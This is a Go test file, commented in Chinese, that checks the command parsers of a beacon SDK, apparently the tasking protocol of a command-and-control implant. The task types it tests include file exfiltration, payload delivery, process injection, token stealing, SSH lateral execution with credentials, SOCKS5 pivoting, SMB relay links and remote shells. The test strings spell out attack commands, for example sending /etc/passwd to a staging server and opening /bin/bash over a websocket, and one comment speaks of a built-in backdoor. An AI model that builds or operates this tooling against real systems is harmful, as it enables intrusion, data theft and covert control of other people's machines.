package beaconsdk

import "testing"

func TestTaskTypeLiterals(t *testing.T) {
	want := map[TaskType]string{
		TaskExit: "0x001", TaskSetSleep: "0x002",
		TaskCommand: "0xA1", TaskProcessList: "0xA2", TaskClone: "0xA3",
		TaskListDir: "0xA4", TaskDeliver: "0xA5", TaskExfil: "0xA6",
		TaskDeleteFile: "0xA7", TaskLoadPlugin: "0xA8", TaskCompress: "0xA9",
		TaskKillProcess: "0xAA", TaskRename: "0xB0", TaskMakeDir: "0xB1",
		TaskExecFile: "0xB2", TaskTerminal: "0xB3", TaskInject: "0xB4",
		TaskForward: "0xB5", TaskRelayLink: "0xB6", TaskRelayUnlink: "0xB7",
		TaskLateralExec: "0xB8", TaskTokenOps: "0xB9", TaskPluginControl: "0xAB",
	}
	for typ, literal := range want {
		if string(typ) != literal {
			t.Errorf("任务类型常量 %q 字面量不符", typ)
		}
	}
	if len(want) != 23 {
		t.Fatalf("任务类型常量个数变化：%d", len(want))
	}
}

func TestParsePluginControl(t *testing.T) {
	c, err := ParsePluginControl("list")
	if err != nil || c.Action != PluginControlList {
		t.Fatalf("0xAB list 解析不符：%+v %v", c, err)
	}
	c, err = ParsePluginControl("kill|3")
	if err != nil || c.Action != PluginControlKill || c.Plugin != 3 {
		t.Fatalf("0xAB kill 解析不符：%+v %v", c, err)
	}
	for _, bad := range []string{"", "stop", "kill", "kill|0", "kill|-1", "kill|abc", "kill|3|4", "list|extra"} {
		if _, err := ParsePluginControl(bad); err == nil {
			t.Fatalf("0xAB 非法内容 %q 应报错", bad)
		}
	}
}

func TestParseDeliver(t *testing.T) {
	d, err := ParseDeliver("127.0.0.1:27003|aabbccddeeff00112233445566778899|upd.exe|C:\\Temp")
	if err != nil {
		t.Fatal(err)
	}
	if d.Server != "127.0.0.1:27003" || d.Credential != "aabbccddeeff00112233445566778899" ||
		d.Filename != "upd.exe" || d.TargetDir != "C:\\Temp" {
		t.Fatalf("解析结果不符：%+v", d)
	}
	// 目录段允许包含 |（SplitN 语义：末段不切分）。
	d, err = ParseDeliver("s|cred|name|C:\\a|b")
	if err != nil || d.TargetDir != "C:\\a|b" {
		t.Fatalf("末段应保留管道符：%+v %v", d, err)
	}
	if _, err := ParseDeliver("only|three|parts"); err == nil {
		t.Fatal("段数不足应报错")
	}
}

func TestParseExfil(t *testing.T) {
	e, err := ParseExfil("127.0.0.1:27003|cred|/etc/passwd")
	if err != nil {
		t.Fatal(err)
	}
	if e.TargetPath != "/etc/passwd" {
		t.Fatalf("解析结果不符：%+v", e)
	}
	if _, err := ParseExfil("a|b"); err == nil {
		t.Fatal("段数不足应报错")
	}
}

func TestParsePluginLoadKeepsPipeInParams(t *testing.T) {
	p, err := ParsePluginLoad("127.0.0.1:27003|cred|elf|sh|-c echo|a|b|c")
	if err != nil {
		t.Fatal(err)
	}
	if p.FileType != "elf" || p.ExecMode != "sh" || p.Params != "-c echo|a|b|c" {
		t.Fatalf("参数段被截断：%+v", p)
	}
	b, err := ParsePluginLoad("s|cred|bof|go|QUJD")
	if err != nil || b.FileType != "bof" || b.ExecMode != "go" || b.Params != "QUJD" {
		t.Fatalf("BOF 五段解析不符：%+v %v", b, err)
	}
	if _, err := ParsePluginLoad("s|cred|bof"); err == nil {
		t.Fatal("段数不足应报错")
	}
}

func TestParsePayloadFetch(t *testing.T) {
	p, err := ParsePayloadFetch("127.0.0.1:27003|/r/uuid|cred|4242|deadbeef")
	if err != nil {
		t.Fatal(err)
	}
	pid, err := p.PIDInt()
	if err != nil || pid != 4242 {
		t.Fatalf("PID 解析不符：%d %v", pid, err)
	}
	if p.Route != "/r/uuid" || p.SHA256 != "deadbeef" {
		t.Fatalf("解析结果不符：%+v", p)
	}
	if _, err := ParsePayloadFetch("a|b|c|d"); err == nil {
		t.Fatal("段数不足应报错")
	}
	if _, err := (PayloadFetch{PID: "0"}).PIDInt(); err == nil {
		t.Fatal("非法 PID 应报错")
	}
}

func TestParseTerminal(t *testing.T) {
	p, err := ParseTerminal("ws://1.2.3.4:27004/x/y|aabbccddeeff00112233445566778899|/bin/bash")
	if err != nil {
		t.Fatal(err)
	}
	if len(p.SessionKey) != 32 || p.ExecPath != "/bin/bash" {
		t.Fatalf("解析结果不符：%+v", p)
	}
	if _, err := ParseTerminal("a|b"); err == nil {
		t.Fatal("段数不足应报错")
	}
}

func TestParseForward(t *testing.T) {
	// 旧四段格式：缺省 mode=port、transport=direct。
	f, err := ParseForward("ws://1.2.3.4:27006/ctl|0123456789abcdef|10.0.0.5:445|fwd-1")
	if err != nil {
		t.Fatal(err)
	}
	if f.ForwardKey != "0123456789abcdef" || f.Target != "10.0.0.5:445" || f.ForwardID != "fwd-1" {
		t.Fatalf("解析结果不符：%+v", f)
	}
	if f.Mode != ForwardModePort || f.Transport != ForwardTransportDirect {
		t.Fatalf("旧四段缺省值不符：%+v", f)
	}
	// 六段：socks5 + lateral，第 3 段为 "-"。
	f, err = ParseForward("ws://1.2.3.4:27006/ctl|0123456789abcdef|-|fwd-2|socks5|lateral")
	if err != nil || f.Mode != ForwardModeSOCKS5 || f.Transport != ForwardTransportLateral || f.Target != "-" {
		t.Fatalf("六段解析不符：%+v %v", f, err)
	}
	// 第五段缺省时回落 port；第六段缺省时回落 direct。
	f, err = ParseForward("ws://h/ctl|0123456789abcdef|10.0.0.5:445|fwd-3||lateral")
	if err != nil || f.Mode != ForwardModePort || f.Transport != ForwardTransportLateral {
		t.Fatalf("缺省段回落不符：%+v %v", f, err)
	}
	// 第五段为空串时回落 port（段位仍按六段切分）。
	f, err = ParseForward("ws://h/ctl|0123456789abcdef|10.0.0.5:445|fwd-4||lateral")
	if err != nil || f.Mode != ForwardModePort || f.Transport != ForwardTransportLateral {
		t.Fatalf("空模式段解析不符：%+v %v", f, err)
	}
	if _, err := ParseForward("a|b|c"); err == nil {
		t.Fatal("段数不足应报错")
	}
	if _, err := ParseForward("ws://h|0123456789abcdef|t|f|bogus"); err == nil {
		t.Fatal("未知模式应报错")
	}
	if _, err := ParseForward("ws://h|0123456789abcdef|t|f|port|bogus"); err == nil {
		t.Fatal("未知传输方式应报错")
	}
}

func TestParseForwardOpen(t *testing.T) {
	// mode=port：三段旧格式（无密文版本）与四段（带 v3）。
	o, err := ParseForwardOpen("open|tok-1|00112233445566778899aabbccddeeff", ForwardModePort)
	if err != nil || o.Token != "tok-1" || o.Target != "" || o.CipherVer != 0 {
		t.Fatalf("port 三段解析不符：%+v %v", o, err)
	}
	o, err = ParseForwardOpen("open|tok-1|00112233445566778899aabbccddeeff|3", ForwardModePort)
	if err != nil || o.Target != "" || o.CipherVer != 3 {
		t.Fatalf("port 四段解析不符：%+v %v", o, err)
	}
	// mode=socks5：目标恒第 4 段，v3 时第 5 段是密文版本。
	o, err = ParseForwardOpen("open|tok-2|00112233445566778899aabbccddeeff|10.0.0.9:3389", ForwardModeSOCKS5)
	if err != nil || o.Target != "10.0.0.9:3389" || o.CipherVer != 0 {
		t.Fatalf("socks5 四段解析不符：%+v %v", o, err)
	}
	o, err = ParseForwardOpen("open|tok-2|00112233445566778899aabbccddeeff|10.0.0.9:3389|3", ForwardModeSOCKS5)
	if err != nil || o.Target != "10.0.0.9:3389" || o.CipherVer != 3 {
		t.Fatalf("socks5 五段解析不符：%+v %v", o, err)
	}
	// socks5 目标为空：调用端回落 0xB5 第 3 段固定目标。
	o, err = ParseForwardOpen("open|tok-3|00112233445566778899aabbccddeeff||3", ForwardModeSOCKS5)
	if err != nil || o.Target != "" || o.CipherVer != 3 {
		t.Fatalf("socks5 空目标解析不符：%+v %v", o, err)
	}
	for _, bad := range []string{"", "open|", "open|tok", "ready|tok|key"} {
		if _, err := ParseForwardOpen(bad, ForwardModePort); err == nil {
			t.Fatalf("非法 open 帧 %q 应报错", bad)
		}
	}
}

func TestParseRelay(t *testing.T) {
	r, err := ParseRelay("xtl1|ws|ws://host/relay|rk|link-1|tcp|bind|10.0.0.5:4444|900|5")
	if err != nil {
		t.Fatal(err)
	}
	if r.Form != RelayFormWS || r.LinkID != "link-1" || r.Transport != "tcp" || r.Direction != "bind" ||
		r.Address != "10.0.0.5:4444" || r.TimeoutSeconds != 900 || r.RetrySeconds != 5 {
		t.Fatalf("解析结果不符：%+v", r)
	}
	// 第 10 段缺省时取默认值（内置后门口径：retry 缺省 5）。
	r, err = ParseRelay("xtl1|ws|ws://h/r|rk|l|smb|reverse|\\\\t\\pipe\\p|600")
	if err != nil || r.RetrySeconds != 5 || r.TimeoutSeconds != 600 {
		t.Fatalf("缺省段解析不符：%+v %v", r, err)
	}
	// stream 形式（设计 §5 定稿）：第 3 段为中继 ws 占位 "-"，不含 relay_key。
	r, err = ParseRelay("xtl1|stream|-|link-2|tcp|reverse|10.0.0.9:4444|600|5")
	if err != nil {
		t.Fatal(err)
	}
	if r.Form != RelayFormStream || r.RelayWS != "" || r.RelayKey != "" || r.LinkID != "link-2" ||
		r.Transport != "tcp" || r.Direction != "reverse" || r.Address != "10.0.0.9:4444" ||
		r.TimeoutSeconds != 600 || r.RetrySeconds != 5 {
		t.Fatalf("stream 九段解析不符：%+v", r)
	}
	// 兼容无占位段的 8 段 stream 写法。
	r, err = ParseRelay("xtl1|stream|link-3|smb|bind|\\\\10.0.0.9\\pipe\\x1|700|5")
	if err != nil || r.LinkID != "link-3" || r.TimeoutSeconds != 700 || r.RetrySeconds != 5 {
		t.Fatalf("stream 八段解析不符：%+v %v", r, err)
	}
	if _, err := ParseRelay("bad1|ws|a|b|c|d|e|f|g"); err == nil {
		t.Fatal("前缀非法应报错")
	}
	if _, err := ParseRelay("xtl1|ws|a"); err == nil {
		t.Fatal("段数不足应报错")
	}
	if _, err := ParseRelay("xtl1|stream|a|b|c"); err == nil {
		t.Fatal("stream 段数不足应报错")
	}
	if _, err := ParseRelay("xtl1|magic|a|b|c|d|e|f|g"); err == nil {
		t.Fatal("未知载体形式应报错")
	}
}

func TestParseRelayClose(t *testing.T) {
	id, err := ParseRelayClose("link-1")
	if err != nil || id != "link-1" {
		t.Fatalf("解析不符：%q %v", id, err)
	}
	if _, err := ParseRelayClose("a|b"); err == nil {
		t.Fatal("含管道符应报错")
	}
	if _, err := ParseRelayClose(" "); err == nil {
		t.Fatal("空 link_id 应报错")
	}
}

func TestParseLateralExec(t *testing.T) {
	p, err := ParseLateralExec("xtle1|ssh|10.0.0.5:22|pw:dXNlcg==:cGFzcw==|127.0.0.1:27003|/r/uuid|cred|leaf.bin|sha|remote.bin|full|link-1|2222")
	if err != nil {
		t.Fatal(err)
	}
	if p.Technique != "ssh" || p.Target != "10.0.0.5:22" || p.Server != "127.0.0.1:27003" ||
		p.Filename != "leaf.bin" || p.SHA256 != "sha" || p.RemoteName != "remote.bin" ||
		p.Cleanup != "full" || p.LinkID != "link-1" || p.ExtraPort != "2222" {
		t.Fatalf("解析结果不符：%+v", p)
	}
	if _, err := ParseLateralExec("xtle1|ssh|t"); err == nil {
		t.Fatal("段数不足应报错")
	}
	if _, err := ParseLateralExec("other|ssh|t|c|a|b|c|d|e|f|g|h|i"); err == nil {
		t.Fatal("前缀非法应报错")
	}
}

func TestParseTokenAction(t *testing.T) {
	s, err := ParseTokenAction("steal|4242")
	if err != nil || s.Action != TokenActionSteal || s.PID != "4242" {
		t.Fatalf("steal 解析不符：%+v %v", s, err)
	}
	m, err := ParseTokenAction("make|dXNlcg==|cGFzcw==|")
	if err != nil || m.UserB64 != "dXNlcg==" || m.PassB64 != "cGFzcw==" || m.LogonType != TokenLogonNetOnly {
		t.Fatalf("make 缺省登录类型解析不符：%+v %v", m, err)
	}
	m, err = ParseTokenAction("make|dXNlcg==|cGFzcw==|interactive")
	if err != nil || m.LogonType != TokenLogonInteractive {
		t.Fatalf("make interactive 解析不符：%+v %v", m, err)
	}
	for _, content := range []string{"revert", "status"} {
		a, err := ParseTokenAction(content)
		if err != nil || a.Action != content {
			t.Fatalf("%s 解析不符：%+v %v", content, a, err)
		}
	}
	for _, bad := range []string{"", "fly|123", "steal|", "make|dXNlcg==", "make|u|p|bogus"} {
		if _, err := ParseTokenAction(bad); err == nil {
			t.Fatalf("%q 应报错", bad)
		}
	}
}

func TestParseExecAndFileOps(t *testing.T) {
	e, err := ParseExecFile("/bin/sh|-c id")
	if err != nil || e.Path != "/bin/sh" || e.Args != "-c id" {
		t.Fatalf("0xB2 解析不符：%+v %v", e, err)
	}
	c, err := ParseCompress("/tmp/a.tar.gz,new.zip")
	if err != nil || c.Path != "/tmp/a.tar.gz" || c.NewName != "new.zip" {
		t.Fatalf("0xA9 解析不符：%+v %v", c, err)
	}
	r, err := ParseRename("/tmp/a,b")
	if err != nil || r.Path != "/tmp/a" || r.NewPath != "b" {
		t.Fatalf("0xB0 解析不符：%+v %v", r, err)
	}
	if _, err := ParseExecFile("nopath"); err == nil {
		t.Fatal("0xB2 段数不足应报错")
	}
	if _, err := ParseCompress("nocomma"); err == nil {
		t.Fatal("0xA9 段数不足应报错")
	}
}

func TestParseSleepAndPID(t *testing.T) {
	if v, err := ParseSleepSeconds("30"); err != nil || v != 30 {
		t.Fatalf("0x002 解析不符：%d %v", v, err)
	}
	if _, err := ParseSleepSeconds("0"); err == nil {
		t.Fatal("0x002 非法秒数应报错")
	}
	if v, err := ParsePID("4242"); err != nil || v != 4242 {
		t.Fatalf("PID 解析不符：%d %v", v, err)
	}
	if _, err := ParsePID("0"); err == nil {
		t.Fatal("PID 0 应报错")
	}
}
